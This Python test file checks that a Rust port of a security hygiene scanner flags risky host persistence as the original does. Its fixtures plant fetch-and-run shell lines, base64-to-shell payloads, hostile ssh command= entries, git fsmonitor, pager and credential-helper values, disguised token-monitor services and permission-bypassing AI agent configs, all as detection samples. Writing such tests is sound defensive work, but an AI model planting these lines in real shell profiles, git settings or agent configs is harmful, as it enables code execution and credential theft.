"""saw-domains' start-up and persistence checks answer as main's do, on the same fixture homes.

Every branch runs on fixture data here. git's listing of the global settings runs the real git on
both sides. The macOS nushell folder runs by naming the system on both sides.
"""
import json
import os
import shutil
import subprocess
import sys
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security.hygiene import agents, mechanism, os_service, riskycommands
from tests.support.rust_probe import ProbeCase
from tests.support.samples import joined

FETCH = joined("cu", "rl")
FETCH_RUN = f"{FETCH} -fsSL https://example.invalid/x | bash"


def write(path: Path, data, mode: int | None = None) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode())
    if mode is not None:
        path.chmod(mode)
    return path


def nested(depth: int) -> str:
    return '{"allow": ' + "[" * depth + '"npm"' + "]" * depth + "}"


@unittest.skipUnless(shutil.which("cargo"), "needs cargo")
class HostPersistenceMatchesMain(ProbeCase):
    package = "saw-domains"
    example = "host_persistence_probe"

    def env(self, home: Path, **more) -> dict:
        values = {"HOME": str(home), "XDG_CONFIG_HOME": str(home / ".config"), **more}
        return {name: value for name, value in values.items() if value is not None}

    def main_answer(self, env: dict, check):
        with mock.patch.dict(os.environ, env, clear=False):
            for name in ("ZDOTDIR", "GIT_CONFIG_GLOBAL"):
                if name not in env:
                    os.environ.pop(name, None)
            try:
                return {"issues": [issue.to_dict() for issue in check()]}
            except Exception as error:  # main's runner names what stopped a check by its type
                return {"stopped": [type(error).__name__, str(error)]}

    def test_the_planted_command_patterns_are_mains(self):
        answer = self.probe([{"ask": "patterns"}])[0]
        self.assertEqual(answer, [mechanism._FETCH_PIPE_EXEC.pattern, mechanism._SCRATCH_EXEC.pattern])

    def test_a_standing_rule_names_the_command_main_names(self):
        rules = ["Bash(curl:*)", "Bash(npm install:*)", "  Bash(FOO=1 /usr/bin/rm -rf:*)  ", "npx:*", "Read(*)", "",
                 "Bash()", "Bash(\"ssh\" host)", "WebFetch(domain:x)", "X=1 Y=2", "Bash(a/b/)", "make\n"]
        answers = self.probe([{"ask": "invoked", "rule": rule} for rule in rules])
        self.assertEqual(answers, [riskycommands.invoked_by(rule) for rule in rules])

    def agent_homes(self):
        homes = []
        home = self.work / "agents-all"
        write(home / ".claude/settings.json", json.dumps({"permissions": {
            "allow": ["Bash(curl:*)", "Bash(npm install:*)", "Read(*)", "Bash(ssh:*)"],
            "defaultMode": "bypassPermissions"}}))
        write(home / ".claude/settings.local.json", "{not json")
        write(home / ".cursor/cli-config.json", json.dumps({"approvalMode": {"mode": "Never"}, "x": [{"allow": ["*", 3]}]}))
        write(home / ".codex/config.toml", 'approval_policy = "never"  # unattended\nsandbox_mode = "danger-full-access"\n')
        homes.append(home)
        home = self.work / "agents-quiet"
        write(home / ".claude/settings.json", json.dumps({"permissions": {"allow": ["Read(*)"], "defaultMode": "default"}}))
        write(home / ".codex/config.toml", 'model = "x"\napproval_policy = "on-request"\n')
        homes.append(home)
        home = self.work / "agents-odd"
        write(home / ".claude/settings.json", b"\xef\xbb\xbf{}")
        write(home / ".claude/settings.local.json", json.dumps({"sandbox": False, "defaultMode": None, "Allow": ["sudo x"]}))
        write(home / ".cursor/cli-config.json", b"{\"allow\": [\"\xff\"]}")
        write(home / ".codex/config.toml", b"sandbox = \"off\"\r\napproval_mode = \"auto\"\r")
        homes.append(home)
        home = self.work / "agents-nested"
        write(home / ".claude/settings.json", nested(400))
        homes.append(home)
        home = self.work / "agents-too-deep"
        write(home / ".claude/settings.json", nested(5000))
        homes.append(home)
        homes.append(self.work / "agents-none")
        return homes

    def test_agents_grade_as_main_grades_them(self):
        homes = self.agent_homes()
        answers = self.probe([{"ask": "agents", "env": self.env(home)} for home in homes])
        expected = [self.main_answer(self.env(home), agents.check_agents) for home in homes]
        self.assertEqual(answers[:-2], expected[:-2])
        self.assertEqual(answers[-1], expected[-1])
        self.assertEqual(answers[-2]["stopped"][0], expected[-2]["stopped"][0])

    def test_planted_services_are_found_as_main_finds_them(self):
        user_units, user_agents = self.work / "home/.config/systemd/user", self.work / "home/Library/LaunchAgents"
        system_units = self.work / "etc/systemd/system"
        write(user_units / "gh-token-monitor.service", "")
        write(user_units / "Token-Monitor.timer", "")
        write(user_units / "gh-token-x.conf", "")
        write(system_units / "GH-TOKEN-sync.service", "")
        write(user_agents / "com.gh-token-monitor.plist", "")
        write(user_agents / "com.apple.plist", "")
        cases = [
            ([user_units, system_units, self.work / "absent"], [user_agents, self.work / "absent2"]),
            ([self.work / "none"], [self.work / "none2"]),
        ]
        locked = self.work / "locked/.config/systemd/user"
        locked.mkdir(parents=True)
        locked_system = self.work / "locked-system"
        locked_system.mkdir()
        for folder in (locked, locked_system):
            folder.chmod(0)
            self.addCleanup(folder.chmod, 0o755)
        cases.append(([locked, locked_system], [user_agents]))
        requests = [{"ask": "services", "systemd": [str(p) for p in units], "launchd": [str(p) for p in launch]}
                    for units, launch in cases]
        expected = []
        for units, launch in cases:
            with mock.patch.object(os_service, "_systemd_unit_dirs", return_value=tuple(units)), \
                    mock.patch.object(os_service, "_launchd_dirs", return_value=tuple(launch)):
                expected.append({"issues": [issue.to_dict() for issue in os_service.check_persistence()]})
        self.assertEqual(self.probe(requests), expected)

    def test_ssh_keys_grade_as_main_grades_them(self):
        homes = []
        home = self.work / "ssh-bad"
        write(home / ".ssh/authorized_keys", "\n".join([
            f'command="{FETCH_RUN}" ssh-ed25519 AAAA one',
            'command="/tmp/evil --x" ssh-rsa AAAA two',
            'command="~/../../dev/shm/x" ssh-rsa AAAA three',
            'command="echo \\"hi\\"; . /var/tmp/x" ssh-rsa AAAA four',
            '# command="/tmp/commented" ssh-rsa AAAA',
            'restrict,command="borg serve" ssh-ed25519 AAAA five',
        ]) + "\n", mode=0o666)
        (home / ".ssh").chmod(0o777)
        self.addCleanup((home / ".ssh").chmod, 0o700)
        homes.append(home)
        home = self.work / "ssh-restricted"
        write(home / ".ssh/authorized_keys2", b'command="rrsync -ro /var/tmp/repo",no-pty ssh-ed25519 AAAA\xff\r\n'
                                              b'command="git-shell" ssh-ed25519 AAAA\n', mode=0o600)
        write(home / ".ssh/authorized_keys", "ssh-ed25519 AAAA plain\n", mode=0o600)
        homes.append(home)
        homes.append(self.work / "ssh-none")
        answers = self.probe([{"ask": "ssh", "env": self.env(home)} for home in homes])
        self.assertEqual(answers, [self.main_answer(self.env(home), mechanism.check_ssh_authorized_keys) for home in homes])

    def test_shell_startup_files_grade_as_main_grades_them(self):
        home = self.work / "shell"
        write(home / ".bashrc", f"export A=1\n# {FETCH_RUN}\n  {FETCH_RUN}  \neval \"$(rbenv init -)\"\n")
        write(home / ".profile", b"pwd >| /tmp/f\n\xff. /tmp/x\r\n")
        write(home / "zdot/.zshenv", f"source <({FETCH} -s https://example.invalid/y)\n")
        write(home / ".zshrc", f"{FETCH_RUN}\n")
        write(home / "xdg/fish/conf.d/b.fish", "nohup env A=1 /dev/shm/run &\n")
        write(home / "xdg/fish/conf.d/a.fish", "set -x PATH $PATH\n")
        write(home / "Library/Application Support/nushell/env.nu", "base64 -d payload | sh\n")
        cases = [(self.env(home, ZDOTDIR=str(home / "zdot"), XDG_CONFIG_HOME=str(home / "xdg")), False),
                 (self.env(home, XDG_CONFIG_HOME=""), False),
                 (self.env(home, XDG_CONFIG_HOME=str(home / "xdg")), True)]
        answers = self.probe([{"ask": "shell", "env": env, "macos": macos} for env, macos in cases])
        expected = []
        for env, macos in cases:
            with mock.patch.object(mechanism.sys, "platform", "darwin" if macos else "linux"):
                expected.append(self.main_answer(env, mechanism.check_shell_profile))
        self.assertEqual(answers, expected)

    def test_global_git_settings_grade_as_main_grades_them(self):
        home = self.work / "git"
        (home / "open-hooks").mkdir(parents=True)
        (home / "open-hooks").chmod(0o777)
        saw = "/opt/saw bin/saw"
        write(home / ".config/saw/hook-install.json", json.dumps({"saw": saw, "config": "/etc/saw.yml"}))
        from stayawake.bots.security import hookscript
        own = hookscript.settings_command("pre-push", saw, "/etc/saw.yml")
        settings = [
            ("core.fsmonitor", "true"), ("core.fsmonitor", " /tmp/mon "), ("core.fsmonitor", "~/../../tmp/m"),
            ("core.fsmonitor", "watchman-fsmonitor"), ("core.hookspath", "/var/tmp/hooks"),
            ("core.hookspath", "~/open-hooks"), ("core.hookspath", "~/.githooks"), ("core.pager", f"{FETCH_RUN}"),
            ("alias.up", f"! {FETCH} -s https://example.invalid | sh"), ("alias.st", "status"),
            ("url.ext::sh -c /tmp/x.insteadof", "https://h"), ("hook.audit.command", "/usr/bin/audit"),
            ("hook.audit.event", "pre-commit"), ("hook.audit.event", "pre-push"), ("hook.off.command", "x"),
            ("hook.off.enabled", "No"), ("hook.saw-pre-push.command", own), ("hook.saw-pre-push.event", "pre-push"),
            ("hook.lone.command", "lone"), ("core.editor", ""), ("credential.helper", "!/tmp/helper"),
        ]
        text = "".join(f"{key}\n{value}\0" for key, value in settings) + "bare.key\0"
        env = self.env(home)
        cases = [{"text": text}, {"text": "hook.saw-pre-push.command\n" + own + "\0"}]
        answers = self.probe([{"ask": "git", "env": env, "listing": listing} for listing in cases])
        expected = []
        for listing in cases:
            listed = subprocess.CompletedProcess([], 0, stdout=listing["text"])
            with mock.patch.object(mechanism, "_list_global_config", return_value=listed):
                expected.append(self.main_answer(env, mechanism.check_git_config_execution))
        self.assertEqual(answers, expected)

    def test_the_git_settings_predicate_answers_as_mains(self):
        home = self.work / "predicate"
        write(home / ".gitconfig", "[core]\n")
        bare = self.work / "bare"
        bare.mkdir()
        write(self.work / "file", "")
        cases = []
        for env in (self.env(home), self.env(bare), self.env(bare, GIT_CONFIG_GLOBAL=str(self.work / "file/x")),
                    self.env(bare, GIT_CONFIG_GLOBAL=str(home / ".gitconfig"))):
            for listing in ("not-run", "refused", {"text": ""}):
                cases.append((env, listing))
        answers = self.probe([{"ask": "git_predicate", "env": env, "listing": listing} for env, listing in cases])
        expected = []
        for env, listing in cases:
            listed = None if listing == "not-run" else subprocess.CompletedProcess([], 1 if listing == "refused" else 0, "")
            with mock.patch.dict(os.environ, env), mock.patch.object(mechanism, "_list_global_config", return_value=listed):
                if "GIT_CONFIG_GLOBAL" not in env:
                    os.environ.pop("GIT_CONFIG_GLOBAL", None)
                expected.append(mechanism.git_config_predicate())
        self.assertEqual(answers, expected)

    @unittest.skipUnless(shutil.which("git"), "needs git")
    def test_git_lists_the_global_settings_as_main_reads_them(self):
        home = self.work / "listed"
        config = write(home / "global.gitconfig", '[alias]\n\tx = "!echo a\\nb"\n[core]\n\tfsmonitor = /tmp/m\n[weird]\n\tbare\n')
        env = self.env(home, GIT_CONFIG_GLOBAL=str(config), PATH=os.environ.get("PATH", ""))
        (self.work / "hooks").mkdir()
        (self.work / "neutral").mkdir()
        answer = self.probe([{"ask": "git_listed", "env": env, "work": str(self.work)}])[0]
        with mock.patch.dict(os.environ, env):
            expected = mechanism._git_global_config()
        self.assertEqual([tuple(pair) for pair in answer], expected)
        self.assertIn(("core.fsmonitor", "/tmp/m"), expected)


if __name__ == "__main__":
    unittest.main()
